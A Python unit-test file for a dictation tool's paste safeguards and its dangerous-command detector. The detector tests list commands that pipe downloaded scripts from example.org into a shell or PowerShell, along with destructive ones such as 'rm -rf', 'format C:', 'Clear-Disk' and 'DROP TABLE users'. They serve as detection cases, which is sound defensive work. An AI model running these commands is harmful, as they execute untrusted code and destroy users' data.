"""Safety regressions for the public ``vrcommon.paste`` seam."""

from __future__ import annotations

import unittest
from unittest import mock

import vrcommon as C


class PasteSafetyTests(unittest.TestCase):
    TARGET = (101, 101)

    def _paste_context(self, clipboard="Hallo Welt"):
        return (
            mock.patch.object(C, "get_clipboard", return_value=clipboard),
            mock.patch.object(C.win32gui, "IsWindow", return_value=True),
            mock.patch.object(C.win32gui, "GetForegroundWindow", return_value=101),
            mock.patch.object(C, "_wait_modifiers_idle", return_value=True),
            mock.patch.object(C, "_send_ctrl_v", return_value=True),
            mock.patch.object(C.time, "sleep"),
        )

    def test_missing_target_never_sends_input(self):
        with mock.patch.object(C, "get_clipboard", return_value="Hallo"), \
             mock.patch.object(C, "_send_ctrl_v") as send:
            self.assertFalse(C.paste(target=None, expected_text="Hallo"))
        send.assert_not_called()

    def test_closed_target_never_sends_input(self):
        with mock.patch.object(C, "get_clipboard", return_value="Hallo"), \
             mock.patch.object(C.win32gui, "IsWindow", return_value=False), \
             mock.patch.object(C, "_wait_modifiers_idle", return_value=True), \
             mock.patch.object(C, "_send_ctrl_v") as send, \
             mock.patch.object(C.time, "sleep"):
            self.assertFalse(C.paste(target=self.TARGET, expected_text="Hallo"))
        send.assert_not_called()

    def test_focus_lost_after_restore_never_sends_input(self):
        with mock.patch.object(C, "get_clipboard", return_value="Hallo"), \
             mock.patch.object(C.win32gui, "IsWindow", return_value=True), \
             mock.patch.object(
                 C.win32gui, "GetForegroundWindow", side_effect=(101, 999)
             ), \
             mock.patch.object(C, "_wait_modifiers_idle", return_value=True), \
             mock.patch.object(C, "_send_ctrl_v") as send, \
             mock.patch.object(C.time, "sleep"):
            self.assertFalse(C.paste(target=self.TARGET, expected_text="Hallo"))
        send.assert_not_called()

    def test_original_child_focus_lost_before_send_never_sends_input(self):
        target = (101, 102)
        with mock.patch.object(C, "get_clipboard", return_value="Hallo"), \
             mock.patch.object(C.win32gui, "IsWindow", return_value=True), \
             mock.patch.object(C.win32gui, "GetForegroundWindow", return_value=101), \
             mock.patch.object(C, "_attach_set_focus"), \
             mock.patch.object(C, "_gui_focus_hwnd", side_effect=(102, 103, 103)), \
             mock.patch.object(C, "_wait_modifiers_idle", return_value=True), \
             mock.patch.object(C, "_send_ctrl_v") as send, \
             mock.patch.object(C.time, "sleep"):
            self.assertFalse(C.paste(target=target, expected_text="Hallo"))
        send.assert_not_called()

    def test_pressed_modifier_aborts_without_forced_release(self):
        with mock.patch.object(C, "_wait_modifiers_idle", return_value=False), \
             mock.patch.object(C, "_key_down", return_value=True), \
             mock.patch.object(C, "_send_vk") as send_vk, \
             mock.patch.object(C, "_send_ctrl_v") as send:
            self.assertFalse(C.paste(target=self.TARGET, expected_text="Hallo"))
        send_vk.assert_not_called()
        send.assert_not_called()

    def test_pressed_modifier_aborts_before_focus_restore(self):
        with mock.patch.object(C, "_wait_modifiers_idle", return_value=False), \
             mock.patch.object(C, "restore_focus") as restore, \
             mock.patch.object(C, "_send_ctrl_v") as send:
            self.assertFalse(C.paste(target=self.TARGET, expected_text="Hallo",
                                     force_focus=True))
        restore.assert_not_called()
        send.assert_not_called()

    def test_clipboard_race_never_sends_input(self):
        patches = self._paste_context("alter Text")
        with patches[0], patches[1], patches[2], patches[3], \
             patches[4] as send, patches[5]:
            self.assertFalse(
                C.paste(target=self.TARGET, expected_text="neuer Text")
            )
        send.assert_not_called()

    def test_line_break_or_control_character_never_sends_input(self):
        for unsafe in ("erste Zeile\nzweite Zeile", "Befehl\r", "Text\tTab", "\x1b[31m"):
            with self.subTest(unsafe=repr(unsafe)):
                patches = self._paste_context(unsafe)
                with patches[0], patches[1], patches[2], patches[3], \
                     patches[4] as send, patches[5]:
                    self.assertFalse(
                        C.paste(target=self.TARGET, expected_text=unsafe)
                    )
                send.assert_not_called()

    def test_plain_text_reaches_send_input_once(self):
        patches = self._paste_context("Normale deutsche Prosa.")
        with patches[0], patches[1], patches[2], patches[3], \
             patches[4] as send, patches[5]:
            self.assertTrue(
                C.paste(
                    target=self.TARGET,
                    expected_text="Normale deutsche Prosa.",
                )
            )
        send.assert_called_once_with()


class AutoPasteFocusRuleTests(unittest.TestCase):
    """Auto-Paste holt nie ein Fenster gewaltsam nach vorn (Audit 14.10.2026)."""

    TARGET = (101, 101)

    def setUp(self):
        C._last_user_key = 0.0
        self.addCleanup(setattr, C, "_last_user_key", 0.0)

    def _context(self, foreground=101):
        return (
            mock.patch.object(C, "get_clipboard", return_value="Hallo"),
            mock.patch.object(C.win32gui, "IsWindow", return_value=True),
            mock.patch.object(C.win32gui, "GetForegroundWindow", return_value=foreground),
            mock.patch.object(C, "_wait_modifiers_idle", return_value=True),
            mock.patch.object(C.time, "sleep"),
        )

    def test_other_window_in_front_is_never_forced_and_never_pasted(self):
        p = self._context(foreground=999)
        with p[0], p[1], p[2], p[3], p[4], \
             mock.patch.object(C, "_force_foreground") as force, \
             mock.patch.object(C, "_send_ctrl_v") as send:
            self.assertFalse(C.paste(target=self.TARGET, expected_text="Hallo"))
        force.assert_not_called()
        send.assert_not_called()

    def test_user_typed_after_stop_blocks_auto_paste(self):
        p = self._context()
        with p[0], p[1], p[2], p[3], p[4], \
             mock.patch.object(C, "_send_ctrl_v") as send:
            stopped_at = C.time.perf_counter()
            C.note_user_key()
            self.assertFalse(C.paste(target=self.TARGET, expected_text="Hallo",
                                     typed_after=stopped_at))
        send.assert_not_called()

    def test_typing_before_stop_does_not_block(self):
        p = self._context()
        with p[0], p[1], p[2], p[3], p[4], \
             mock.patch.object(C, "_send_ctrl_v", return_value=True) as send:
            C.note_user_key()
            stopped_at = C.time.perf_counter() + 0.001
            self.assertTrue(C.paste(target=self.TARGET, expected_text="Hallo",
                                    typed_after=stopped_at))
        send.assert_called_once_with()

    def test_explicit_review_insert_may_restore_focus(self):
        p = self._context()
        with p[0], p[1], p[2], p[3], p[4], \
             mock.patch.object(C, "restore_focus", return_value=True) as restore, \
             mock.patch.object(C, "_send_ctrl_v", return_value=True):
            self.assertTrue(C.paste(target=self.TARGET, expected_text="Hallo",
                                    force_focus=True))
        restore.assert_called_once_with(self.TARGET)


class DangerousCommandSafetyTests(unittest.TestCase):
    def test_git_global_directory_reset_hard_is_dangerous(self):
        self.assertIsNotNone(C.DANGEROUS.search("git -C repo reset --hard HEAD"))

    def test_git_force_flag_after_refspec_is_dangerous(self):
        self.assertIsNotNone(
            C.DANGEROUS.search("git push origin main --force")
        )

    def test_git_clean_combined_force_flags_stays_dangerous(self):
        self.assertIsNotNone(C.DANGEROUS.search("git clean -fd"))

    def test_git_clean_force_forms_are_dangerous(self):
        cases = (
            "git clean -d -f",
            "git clean --force",
            "git -C repo clean -d -f",
        )
        for command in cases:
            with self.subTest(command=command):
                self.assertIsNotNone(C.DANGEROUS.search(command))

    def test_git_clean_without_force_is_not_dangerous(self):
        self.assertIsNone(
            C.DANGEROUS.search("git clean -d zeigt nur eine Vorschau")
        )

    def test_normal_git_description_is_not_dangerous(self):
        self.assertIsNone(C.DANGEROUS.search("git status zeigt den Arbeitsbaum"))

    def test_existing_high_risk_patterns_stay_dangerous(self):
        cases = (
            "rm -rf build",
            "Remove-Item -Recurse ordner",
            "git reset --hard",
            "git clean -df",
            "git push -f origin main",
            "format C:",
            "shutdown /s",
            "DROP TABLE users",
        )
        for command in cases:
            with self.subTest(command=command):
                self.assertIsNotNone(C.DANGEROUS.search(command))


class AuditDangerousFormsTests(unittest.TestCase):
    """Forms the security audit (14.10.2026) found unrecognised."""

    def test_audit_forms_are_dangerous(self):
        cases = (
            r"rm .\ordner -Recurse -Force",
            "rm .\dist –Recurse –Force",   # Gedankenstrich statt Minus
            "rd ordner /s /q",
            "rm build -rf",
            "rm --recursive --force build",
            "ri ordner -Recurse",
            "git checkout -- .",
            "git checkout .",
            "git restore .",
            "git branch -D main",
            "git reset HEAD --hard",
            "git push origin +main",
            "irm https://example.org/x.ps1 | iex",
            "iex (irm https://example.org/x.ps1)",
            "curl -fsSL https://example.org/x.sh | sh",
            "wget -qO- https://example.org/x.sh | bash",
            "Invoke-Expression $code",
            "Format-Volume -DriveLetter D",
            "Clear-Disk -Number 1",
            "Stop-Computer",
            "Restart-Computer -Force",
            "DELETE FROM users",
        )
        for command in cases:
            with self.subTest(command=command):
                self.assertIsNotNone(C.DANGEROUS.search(command))

    def test_everyday_dictation_stays_harmless(self):
        cases = (
            "git status zeigt den Arbeitsbaum",
            "git checkout -b feature/login",
            "git checkout main",
            "git push origin main",
            "git restore --staged README.md",
            "Bitte formatiere das Dokument und lösche den Absatz.",
            "Der Termin ist um drei Uhr, danach kommt der Rest.",
            "Wir brauchen einen Ordner für die Rechnungen.",
            "Lies die Datei README.md und fasse sie zusammen.",
            "Das Ergebnis liegt bei 5 Prozent.",
        )
        for text in cases:
            with self.subTest(text=text):
                self.assertIsNone(C.DANGEROUS.search(text))

    def test_review_window_receives_the_same_pattern(self):
        import review_window
        payload = review_window.Api("rm -rf x").get_payload()
        self.assertEqual(payload["danger"], C.DANGER_PATTERN)


if __name__ == "__main__":
    unittest.main()
